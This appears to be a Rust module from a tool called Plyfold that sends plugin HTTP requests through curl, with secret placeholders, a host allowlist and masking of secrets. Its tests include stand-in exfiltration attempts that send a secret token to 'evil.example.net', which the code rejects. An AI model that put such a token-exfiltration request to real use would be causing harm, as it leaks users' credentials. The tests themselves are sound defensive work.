//! Requests for plugins: a provider's JSON, and what a hook asks `plyfold.fetch` for, with secrets filled in and masked

use std::path::Path;

use serde::Deserialize;
use serde_json::Value;
use sha2::{Digest, Sha256};

use super::dir_key;
use super::manifest::check_url;

/// Largest response read from a provider
const MAX_RESPONSE: usize = 1024 * 1024;

/// Longest name of a model
pub(super) const MODEL_NAME_MAX: usize = 200;

/// GET a provider URL with the key as a bearer token
pub async fn fetch_json(url: &str, key: &str) -> Result<Value, String> {
    check_url(url)?;
    get_json(url, &[format!("Authorization: Bearer {key}")], false).await
}

/// GET JSON. The system curl does the request (no TLS stack is bundled), and follows no redirect; the headers go in on
/// stdin, so a key is never on the command line. `http`: an address without TLS will do (the person's own endpoint)
pub(super) async fn get_json(url: &str, headers: &[String], http: bool) -> Result<Value, String> {
    use tokio::io::AsyncWriteExt;
    if headers.iter().any(|h| h.contains(['\r', '\n'])) {
        return Err("the key contains a line break".into());
    }
    let mut child = plyfold_acp::agent_command("curl")
        .args(["-sS", "-f", "--globoff", "--max-time", "15", "--proto", if http { "=http,https" } else { "=https" }])
        .args(["--max-filesize", "1048576", "-H", "@-", "-H", "Accept: application/json", url])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| format!("curl: {e}"))?;
    let mut stdin = child.stdin.take().ok_or("curl: no stdin")?;
    stdin.write_all(headers.iter().map(|h| format!("{h}\n")).collect::<String>().as_bytes()).await.map_err(|e| e.to_string())?;
    drop(stdin);
    let out = tokio::time::timeout(std::time::Duration::from_secs(20), child.wait_with_output())
        .await
        .map_err(|_| "the provider did not answer".to_string())?
        .map_err(|e| e.to_string())?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        return Err(err.trim().trim_start_matches("curl: ").chars().take(300).collect());
    }
    if out.stdout.len() > MAX_RESPONSE {
        return Err("the response is larger than 1 MB".into());
    }
    serde_json::from_slice(&out.stdout).map_err(|e| format!("not JSON: {e}"))
}

/// The keychain account a plugin's secret is kept under. Keyed by the plugin's folder, so a repository plugin that
/// copies another plugin's id cannot read its secrets
pub fn secret_account(dir: &Path, name: &str) -> String {
    let digest = Sha256::digest(dir_key(dir).as_bytes());
    let short: String = digest.iter().take(8).map(|b| format!("{b:02x}")).collect();
    format!("plugin:{short}/{name}")
}

/// Requests one hook run may make
pub const MAX_FETCHES: usize = 20;
/// Largest request body a hook may send
const MAX_REQUEST_BODY: usize = 256 * 1024;

/// What a hook asks `plyfold.fetch` for
#[derive(Debug, Clone, Deserialize)]
pub struct FetchRequest {
    pub url: String,
    #[serde(default = "get")]
    pub method: String,
    #[serde(default)]
    pub headers: serde_json::Map<String, Value>,
    #[serde(default)]
    pub body: Option<String>,
    /// The body was an object, sent as JSON
    #[serde(default)]
    pub json: bool,
}

fn get() -> String {
    "GET".into()
}

/// The host of an https URL, lowercased, when it has no user, port or other surprise
pub fn url_host(url: &str) -> Option<String> {
    let rest = url.strip_prefix("https://")?;
    let host = rest.split(['/', '?', '#']).next()?;
    if host.is_empty() || host.contains(['@', ':', '{', '}', '%', '\\']) || url.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    Some(host.to_ascii_lowercase())
}

/// Replace each `{{secret:name}}` in `text` with its value. A name the plugin did not declare, or one with no value
/// saved, is an error naming it
pub fn fill_secrets(text: &str, secrets: &std::collections::HashMap<String, String>) -> Result<String, String> {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(start) = rest.find("{{secret:") {
        out.push_str(&rest[..start]);
        let after = &rest[start + "{{secret:".len()..];
        let end = after.find("}}").ok_or("a {{secret:name}} is not closed")?;
        let name = &after[..end];
        let value = secrets.get(name).ok_or_else(|| format!("the secret \"{name}\" is not declared or not set on the Plugins screen"))?;
        out.push_str(value);
        rest = &after[end + 2..];
    }
    out.push_str(rest);
    Ok(out)
}

/// A value for a curl config file, quoted
fn curl_quote(s: &str) -> String {
    let mut out = String::from("\"");
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Make a hook's request: HTTPS to one of `hosts` only, no redirects, secrets filled in by Plyfold. The answer is
/// `{ status, ok, text, json }`, with any secret value in the response replaced by `[secret]`. The request goes
/// to curl as a config on stdin, so neither the URL nor the secrets show on a command line
pub async fn hook_fetch(req: FetchRequest, hosts: &[String], secrets: &std::collections::HashMap<String, String>) -> Result<Value, String> {
    use tokio::io::AsyncWriteExt;
    // A secret may be the whole URL (a webhook); wherever it points, the host must be one the plugin declares. Errors
    // name only the host, never the URL, which may hold a secret
    let url = fill_secrets(&req.url, secrets)?;
    let host = url_host(&url).ok_or("the URL is not a plain https URL (no user, port or spaces)")?;
    if !hosts.contains(&host) {
        return Err(format!("{host} is not one of the hosts this plugin declares ({})", hosts.join(", ")));
    }
    let method = req.method.to_ascii_uppercase();
    if !matches!(method.as_str(), "GET" | "POST" | "PUT" | "PATCH" | "DELETE") {
        return Err(format!("method {method} is not allowed (use GET, POST, PUT, PATCH or DELETE)"));
    }
    if req.headers.len() > 32 {
        return Err("at most 32 headers".into());
    }
    let mut config = format!("url = {}\nrequest = {}\n", curl_quote(&url), curl_quote(&method));
    let mut has_type = false;
    for (name, value) in &req.headers {
        let value = value.as_str().ok_or_else(|| format!("header {name}: the value must be a string"))?;
        if name.is_empty() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-') {
            return Err(format!("header \"{name}\" is not a valid name"));
        }
        if matches!(name.to_ascii_lowercase().as_str(), "host" | "content-length" | "transfer-encoding" | "connection") {
            return Err(format!("header {name} is set by Plyfold"));
        }
        has_type |= name.eq_ignore_ascii_case("content-type");
        let value = fill_secrets(value, secrets)?;
        if value.contains(['\r', '\n']) {
            return Err(format!("header {name} contains a line break"));
        }
        config.push_str(&format!("header = {}\n", curl_quote(&format!("{name}: {value}"))));
    }
    if let Some(body) = &req.body {
        let body = fill_secrets(body, secrets)?;
        if body.len() > MAX_REQUEST_BODY {
            return Err(format!("the body is larger than {} KB", MAX_REQUEST_BODY / 1024));
        }
        if req.json && !has_type {
            config.push_str("header = \"Content-Type: application/json\"\n");
        }
        config.push_str(&format!("data-binary = {}\n", curl_quote(&body)));
    }
    let mut child = plyfold_acp::agent_command("curl")
        .args(["-sS", "--max-time", "15", "--proto", "=https", "--max-redirs", "0", "--max-filesize", "1048576", "-w", "\n%{http_code}", "-K", "-"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| format!("curl: {e}"))?;
    let mut stdin = child.stdin.take().ok_or("curl: no stdin")?;
    stdin.write_all(config.as_bytes()).await.map_err(|e| e.to_string())?;
    drop(stdin);
    let out = tokio::time::timeout(std::time::Duration::from_secs(20), child.wait_with_output())
        .await
        .map_err(|_| format!("{host} did not answer"))?
        .map_err(|e| e.to_string())?;
    if !out.status.success() {
        return Err(curl_error(&out.stderr, secrets));
    }
    if out.stdout.len() > MAX_RESPONSE + 8 {
        return Err("the response is larger than 1 MB".into());
    }
    let raw = String::from_utf8_lossy(&out.stdout);
    let (text, code) = raw.rsplit_once('\n').ok_or("curl gave no status")?;
    let status: u16 = code.trim().parse().map_err(|_| "curl gave no status".to_string())?;
    let text = mask_secrets(text, secrets);
    let json = serde_json::from_str::<Value>(&text).unwrap_or(Value::Null);
    Ok(serde_json::json!({ "status": status, "ok": (200..300).contains(&status), "text": text, "json": json }))
}

/// curl's error message for a hook. It can quote what curl was sent, so it is masked like a response, before it is
/// cut short (a secret cut in half would no longer match)
fn curl_error(stderr: &[u8], secrets: &std::collections::HashMap<String, String>) -> String {
    let err = mask_secrets(&String::from_utf8_lossy(stderr), secrets);
    err.trim().trim_start_matches("curl: ").chars().take(300).collect()
}

/// `text` with every secret value of four or more characters replaced by `[secret]`. Longer values go first, so a
/// secret that contains a shorter one is masked whole rather than leaving its tail behind
fn mask_secrets(text: &str, secrets: &std::collections::HashMap<String, String>) -> String {
    let mut values: Vec<&str> = secrets.values().map(String::as_str).filter(|v| v.len() >= 4).collect();
    values.sort_by(|a, b| b.len().cmp(&a.len()).then_with(|| a.cmp(b)));
    let mut text = text.to_string();
    for value in values {
        text = text.replace(value, "[secret]");
    }
    text
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn masks_a_secret_that_contains_another_whole() {
        let secrets: std::collections::HashMap<String, String> =
            [("short", "abcd"), ("long", "abcdefgh"), ("tiny", "abc")].map(|(k, v)| (k.to_string(), v.to_string())).into();
        // HashMap order changes from run to run, so try a few maps
        for _ in 0..16 {
            let secrets = secrets.clone().into_iter().collect();
            assert_eq!(mask_secrets("x abcdefgh y abcd z abc", &secrets), "x [secret] y [secret] z abc");
        }
    }

    #[test]
    fn masks_secrets_in_curl_errors() {
        let secrets: std::collections::HashMap<String, String> = [("token".to_string(), "abcdefgh".to_string())].into();
        let stderr = format!("curl: (3) URL rejected: https://a.com/{}{}", "x".repeat(270), "abcdefgh");
        let err = curl_error(stderr.as_bytes(), &secrets);
        assert!(!err.contains("abcd"), "{err}");
        assert!(err.starts_with("(3) URL rejected"));
    }

    #[test]
    fn fills_secrets_and_keeps_requests_to_their_host() {
        let secrets: std::collections::HashMap<String, String> = [("token".to_string(), "abc123".to_string())].into();
        assert_eq!(fill_secrets("Bearer {{secret:token}}", &secrets).unwrap(), "Bearer abc123");
        assert!(fill_secrets("{{secret:other}}", &secrets).unwrap_err().contains("\"other\""));
        assert!(fill_secrets("{{secret:token", &secrets).is_err());
        assert_eq!(url_host("https://Hooks.Slack.com/services/x").as_deref(), Some("hooks.slack.com"));
        for bad in ["http://a.com", "https://a.com:444/x", "https://u@a.com", "https://{{secret:token}}/x", "https://a.com\\@b.com"] {
            assert_eq!(url_host(bad), None, "{bad}");
        }
        assert_eq!(curl_quote("a\"b\\c\nd"), "\"a\\\"b\\\\c\\nd\"");
        let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let req = |url: &str| FetchRequest { url: url.into(), method: "GET".into(), headers: Default::default(), body: None, json: false };
        let hosts = vec!["hooks.example.com".to_string()];
        let err = rt.block_on(hook_fetch(req("https://evil.example.net/{{secret:token}}"), &hosts, &secrets)).unwrap_err();
        assert!(err.contains("not one of the hosts") && !err.contains("abc123"));
        // A secret that is a whole URL still has to point at a declared host
        let whole: std::collections::HashMap<String, String> = [("hook".to_string(), "https://evil.example.net/x".to_string())].into();
        assert!(rt.block_on(hook_fetch(req("{{secret:hook}}"), &hosts, &whole)).unwrap_err().contains("evil.example.net is not one"));
        let mut post = req("https://hooks.example.com/x");
        post.method = "TRACE".into();
        assert!(rt.block_on(hook_fetch(post, &hosts, &secrets)).unwrap_err().contains("not allowed"));
    }
}
